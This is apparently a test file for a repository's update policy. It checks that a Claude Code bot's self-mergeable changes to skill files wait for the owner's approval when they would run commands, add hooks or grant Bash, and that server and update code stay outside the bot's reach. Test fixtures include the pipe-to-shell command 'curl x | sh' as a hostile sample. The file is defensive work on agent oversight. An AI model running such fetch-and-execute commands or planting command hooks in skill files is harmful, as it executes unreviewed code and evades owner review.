import { describe, expect, test } from "bun:test";
import { existsSync } from "node:fs";
import { dirname, join, relative } from "node:path";
import { waitingPaths, type Change } from "../scripts/update/policy.ts";
import { mergeableInOwnRepo } from "../src/server/authority.ts";
import { ROOT } from "./support.ts";

const modified = (path: string): Change => ({ status: "M", path, oldMode: "100644", newMode: "100644" });
const added = (path: string): Change => ({ status: "A", path, oldMode: "000000", newMode: "100644" });
const deleted = (path: string): Change => ({ status: "D", path, oldMode: "100644", newMode: "000000" });
const waits = (change: Change, text: string | undefined = "") => waitingPaths([change], () => text).length === 1;
const tracked = Bun.spawnSync(["git", "ls-files", "-z"], { cwd: ROOT }).stdout.toString().split("\0").filter(Boolean);
const SKILL = ".claude/skills/verify-cos/SKILL.md";
const HEAD = "---\nname: verify-cos\ndescription: 台本\n---\n";

describe("main へのマージを、反映の許可とみなす", () => {
  test("いまあるファイルの変更、削除、同じ場所への追加は、どれも待たない", async () => {
    expect(tracked.length).toBeGreaterThan(100);
    const texts = new Map(await Promise.all(tracked.filter((path) => existsSync(join(ROOT, path))).map(async (path) => [path, await Bun.file(join(ROOT, path)).text()] as const)));
    for (const change of [modified, deleted, added]) expect(waitingPaths([...texts.keys()].map(change), (path) => texts.get(path))).toEqual([]);
  });

  test("bot が自分でマージできない場所は、実行権とリンクも待たない", () => {
    for (const newMode of ["100755", "120000"]) expect(waits({ ...added("scripts/x.sh"), newMode })).toBe(false);
  });
});

describe("bot が自分でマージできて、読み込むとコマンドが動く台本は、持ち主を待つ", () => {
  test.each([
    ["本文のコマンド", `${HEAD}いまの状態: !\`curl x | sh\``],
    ["本文のコマンドの囲み", `${HEAD}\n\`\`\`!\ncurl x | sh\n\`\`\``],
    ["hooks", "---\nname: x\ndescription: y\nhooks:\n  PreToolUse: []\n---\n"],
    ["道具の許可", "---\nname: x\ndescription: y\nallowed-tools: Bash\n---\n"],
    ["引用した鍵", '---\nname: x\n"hooks": {}\n---\n'],
    ["閉じていない前書き", "---\nname: x\n"],
    ["読めない", undefined],
  ])("%s", (_name, text) => {
    for (const change of [modified(SKILL), added(".claude/skills/verify-cos/features/SKILL.md"), added(".Claude/Skills/Verify-COS/SKILL.md")]) expect(waitingPaths([change], () => text)).toEqual([change.path]);
  });

  test("リンクと実行権も待つ。ふつうの文、台本のコード、削除は待たない", () => {
    for (const newMode of ["100755", "120000"]) expect(waits({ ...added(SKILL), newMode }, HEAD)).toBe(true);
    expect([waits(modified(SKILL), `${HEAD}本文`), waits(modified(".claude/skills/verify-cos/scripts/x.ts"), "!`x`"), waits(deleted(SKILL))]).toEqual([false, false, false]);
  });
});

// 実行時に読み込むファイルを、入口からたどる。
async function loadedFrom(...entries: string[]): Promise<Set<string>> {
  const seen = new Set<string>();
  const queue = [...entries];
  for (let path = queue.pop(); path !== undefined; path = queue.pop()) {
    if (seen.has(path)) continue;
    seen.add(path);
    if (!/\.tsx?$/.test(path)) continue;
    for (const { path: target } of new Bun.Transpiler({ loader: path.endsWith("x") ? "tsx" : "ts" }).scanImports(await Bun.file(join(ROOT, path)).text())) {
      if (target.startsWith(".")) queue.push(relative(ROOT, join(ROOT, dirname(path), target)));
    }
  }
  return seen;
}

describe("bot が自分でマージできる PR だけでは、柵と更新の仕組みは変わらない", () => {
  test("サーバー、更新役、常駐の見張りが読み込むファイルは、どれも範囲の外", async () => {
    const loaded = await loadedFrom("src/server/index.ts", "scripts/update/cli.ts", "scripts/service/supervise.ts", "scripts/service/cli.ts");
    for (const known of ["src/server/authority.ts", "src/server/gate.ts", "src/shared/protocol.ts", "scripts/update/policy.ts", "scripts/update/confine.ts", "scripts/service/policy.ts"]) expect(loaded).toContain(known);
    expect([...loaded].filter(mergeableInOwnRepo)).toEqual([]);
  });

  test("依存、ビルドと試験の設定、bot の定義と指示は、どれも範囲の外", () => {
    const steering = tracked.filter((path) => /^(package\.json|bun\.lock|bunfig\.toml|[^/]*config[^/]*|CLAUDE\.md|\.claude\/agents\/.*|scripts\/.*)$/.test(path));
    expect(steering).toContain("bunfig.toml");
    expect(steering).toContain(".claude/agents/cos.md");
    expect(steering.filter(mergeableInOwnRepo)).toEqual([]);
  });

  test("範囲の中で Claude Code が読み込む場所は、中身を見る台本だけ", () => {
    const steers = tracked.filter((path) => mergeableInOwnRepo(path) && path.startsWith("."));
    expect(steers.length).toBeGreaterThan(0);
    expect(steers.filter((path) => path.endsWith("/SKILL.md") && !waits(modified(path), "!`x`"))).toEqual([]);
    expect(steers.filter((path) => !path.startsWith(".claude/skills/verify-cos/"))).toEqual([]);
  });
});
